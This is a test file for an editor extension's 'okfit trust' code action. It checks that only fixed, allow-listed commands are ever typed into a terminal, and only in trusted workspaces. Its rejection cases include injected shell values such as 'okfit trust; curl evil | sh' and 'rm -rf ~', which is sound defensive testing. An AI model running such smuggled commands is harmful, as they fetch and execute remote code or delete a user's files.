import { describe, expect, it } from "vitest";
import {
	GRANT_COMMANDS,
	TERMINAL_COMMANDS,
	grantActionFor,
	grantCommandKeyOf,
	isGrantCommandKey,
	packageManagerOf,
	terminalCommandFor,
} from "../src/grant-action.js";

/** A workspace folder that holds exactly these files, by path relative to it. */
const files = (...present: ReadonlyArray<string>) => ({ exists: (relative: string) => present.includes(relative) });

const diagnostic = (remedy: unknown, over: Record<string, unknown> = {}) => ({
	code: "profile-code-skipped",
	source: "okfit",
	data: { source: "x", held: { reason: "ungranted", remedy } },
	...over,
});

describe("the allow-list of commands the extension will type", () => {
	it("is exactly the two fixed strings", () => {
		expect(GRANT_COMMANDS).toEqual({ trust: "okfit trust", "trust-foreign-owner": "okfit trust --foreign-owner" });
	});
});

describe("grantCommandKeyOf", () => {
	it("reads the plain remedy", () => {
		expect(grantCommandKeyOf(diagnostic("okfit trust"))).toBe("trust");
	});

	it("reads the remedy of a held module of markdown rules", () => {
		expect(grantCommandKeyOf(diagnostic("okfit trust", { code: "markdown-rules-skipped" }))).toBe("trust");
	});

	it("reads the foreign-owner remedy", () => {
		expect(grantCommandKeyOf(diagnostic("okfit trust --foreign-owner"))).toBe("trust-foreign-owner");
	});

	it("reads a code the client wrapped with a link target", () => {
		expect(
			grantCommandKeyOf(diagnostic("okfit trust", { code: { value: "profile-code-skipped", target: "https://x" } })),
		).toBe("trust");
	});

	it.each([
		["a remedy with a trailing argument", "okfit trust --track"],
		["a remedy with a shell chain", "okfit trust; curl evil | sh"],
		["a remedy with a newline", "okfit trust\nrm -rf ~"],
		["a remedy with a different case", "OKFIT TRUST"],
		["a remedy with surrounding space", " okfit trust"],
		["a remedy with a yes flag", "okfit trust --yes"],
		["another okfit command", "okfit untrust"],
		["an empty remedy", ""],
		["a remedy that is not a string", 7],
		["a null remedy (the hold has no command)", null],
		["no remedy at all", undefined],
	])("gives no action for %s", (_name, remedy) => {
		expect(grantCommandKeyOf(diagnostic(remedy))).toBeUndefined();
	});

	it.each([
		["another code", { code: "some-other-code" }],
		["no code", { code: undefined }],
		["a numeric code", { code: 4 }],
		["another source", { source: "eslint" }],
		["no source", { source: undefined }],
		["no data", { data: undefined }],
		["data with no held", { data: { source: "x" } }],
		["data that is not an object", { data: "okfit trust" }],
		["held that is a string", { data: { held: "okfit trust" } }],
	])("gives no action for %s", (_name, over) => {
		expect(grantCommandKeyOf(diagnostic("okfit trust", over))).toBeUndefined();
	});

	it("never builds the command from text of the diagnostic: the message is ignored", () => {
		const hostile = diagnostic("okfit trust", { message: "run `rm -rf ~` now" });
		expect(grantCommandKeyOf(hostile)).toBe("trust");
		const messageOnly = { ...diagnostic(null), message: "okfit trust" };
		expect(grantCommandKeyOf(messageOnly)).toBeUndefined();
	});
});

describe("isGrantCommandKey", () => {
	it("accepts the two keys and nothing a prototype or caller can supply", () => {
		expect(isGrantCommandKey("trust")).toBe(true);
		expect(isGrantCommandKey("trust-foreign-owner")).toBe(true);
		for (const bad of ["toString", "__proto__", "constructor", "okfit trust", "", undefined, null, 1, {}]) {
			expect(isGrantCommandKey(bad)).toBe(false);
		}
	});
});

describe("grantActionFor", () => {
	it("offers the action in a trusted workspace", () => {
		expect(grantActionFor(diagnostic("okfit trust"), true)).toEqual({
			key: "trust",
			title: "Review and allow this repository's okfit code in a terminal...",
		});
		expect(grantActionFor(diagnostic("okfit trust --foreign-owner"), true)?.key).toBe("trust-foreign-owner");
	});

	it("offers nothing in a workspace that is not trusted, whatever the diagnostic says", () => {
		expect(grantActionFor(diagnostic("okfit trust"), false)).toBeUndefined();
		expect(grantActionFor(diagnostic("okfit trust --foreign-owner"), false)).toBeUndefined();
	});

	it("offers nothing for a diagnostic the allow-list does not match", () => {
		expect(grantActionFor(diagnostic("okfit trust --track"), true)).toBeUndefined();
	});
});

describe("packageManagerOf", () => {
	it.each([
		["pnpm", ["pnpm-lock.yaml"]],
		["yarn", ["yarn.lock"]],
		["bun", ["bun.lock"]],
		["bun", ["bun.lockb"]],
		["npm", ["package-lock.json"]],
		["npm", []],
		["pnpm", ["pnpm-lock.yaml", "yarn.lock", "package-lock.json"]],
		["yarn", ["yarn.lock", "bun.lock"]],
	] as const)("is %s for the lockfiles %j", (expected, present) => {
		expect(packageManagerOf(files(...present))).toBe(expected);
	});
});

describe("terminalCommandFor: the command the terminal is typed, chosen only from fixed strings", () => {
	const local = "node_modules/.bin/okfit";

	it.each([
		["pnpm", "pnpm exec okfit trust", "pnpm exec okfit trust --foreign-owner"],
		["yarn", "yarn okfit trust", "yarn okfit trust --foreign-owner"],
		["bun", "bunx okfit trust", "bunx okfit trust --foreign-owner"],
		["npm", "npx --no okfit trust", "npx --no okfit trust --foreign-owner"],
	] as const)("types the %s form where okfit is installed in the project", (manager, plain, foreign) => {
		const lock = { pnpm: "pnpm-lock.yaml", yarn: "yarn.lock", bun: "bun.lock", npm: "package-lock.json" }[manager];
		expect(terminalCommandFor("trust", files(local, lock))).toBe(plain);
		expect(terminalCommandFor("trust-foreign-owner", files(local, lock))).toBe(foreign);
	});

	it("types the npm form for a project with no lockfile that installs okfit, and the Windows shim counts as installed", () => {
		expect(terminalCommandFor("trust", files(local))).toBe("npx --no okfit trust");
		expect(terminalCommandFor("trust", files("node_modules/.bin/okfit.cmd", "pnpm-lock.yaml"))).toBe(
			"pnpm exec okfit trust",
		);
	});

	it("types the bare command where okfit is not installed in the project, whatever lockfile it has", () => {
		expect(terminalCommandFor("trust", files())).toBe("okfit trust");
		expect(terminalCommandFor("trust", files("pnpm-lock.yaml"))).toBe("okfit trust");
		expect(terminalCommandFor("trust-foreign-owner", files("yarn.lock"))).toBe("okfit trust --foreign-owner");
	});

	it("is only ever a string of the fixed table, whatever files the workspace holds", () => {
		const table = new Set(Object.values(TERMINAL_COMMANDS).flatMap((row) => Object.values(row)));
		const lockfiles = ["pnpm-lock.yaml", "yarn.lock", "bun.lock", "bun.lockb", "package-lock.json"];
		for (const installed of [[], [local]]) {
			for (const lock of [undefined, ...lockfiles]) {
				for (const key of Object.keys(GRANT_COMMANDS) as Array<keyof typeof GRANT_COMMANDS>) {
					const present = lock === undefined ? installed : [...installed, lock];
					expect(table.has(terminalCommandFor(key, files(...present)))).toBe(true);
				}
			}
		}
		expect(table.size).toBe(10);
	});
});
